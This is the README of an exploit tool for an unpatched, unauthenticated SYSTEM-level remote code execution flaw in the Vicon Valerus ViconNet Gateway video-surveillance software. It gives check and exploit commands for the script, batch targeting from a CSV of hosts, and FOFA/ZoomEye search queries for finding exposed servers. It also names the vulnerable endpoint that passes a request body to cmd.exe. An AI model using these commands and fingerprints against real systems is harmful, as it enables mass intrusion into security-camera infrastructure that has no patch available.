# Vicon Valerus ViconNet Gateway (no CVE) pre-auth SYSTEM RCE

## Usage

Unified entry: `python3 exp.py [mode] [host or file] [port] [cmd] [-o out.json]`

```bash
# Non-destructive check (TCP + /NVR/api/v1 reachability)
python3 exp.py check 192.0.2.10 8084

# RCE (default command: whoami > vicon_whoami.txt)
python3 exp.py exploit 192.0.2.10 8084 'whoami > vicon_whoami.txt'

# Batch (CSV: host,port)
python3 exp.py check targets.csv -o out.json
```

## FOFA / ZoomEye Fingerprints

Exact features probed by the script: `GET /NVR/api/v1/` (reachable without auth);
`POST /NVR/api/v1/upgrades/multiformat-file-Execute/start`; ports 8084/8444.

```text
FOFA:    (port="8084" || port="8444") && (body="ViconNet" || body="/NVR/api/v1")
ZoomEye: port:8084 || port:8444 || title:"ViconNet"
```

## Root Cause

1. VII.NVR.Host.exe (OWIN self-hosted ASP.NET Web API) listens on 8084/8444; none of the 8 middlewares
   require authentication.
2. `POST /NVR/api/v1/upgrades/multiformat-file-Execute/start` takes a `[FromBody] string cmd`, concatenates
   `cmd.exe /c <cmd>` and calls `Process.Start`.
3. The service runs as LocalSystem → unauthenticated SYSTEM RCE.

Affects 25.200.46.0; no CVE, no official patch — restrict network exposure.
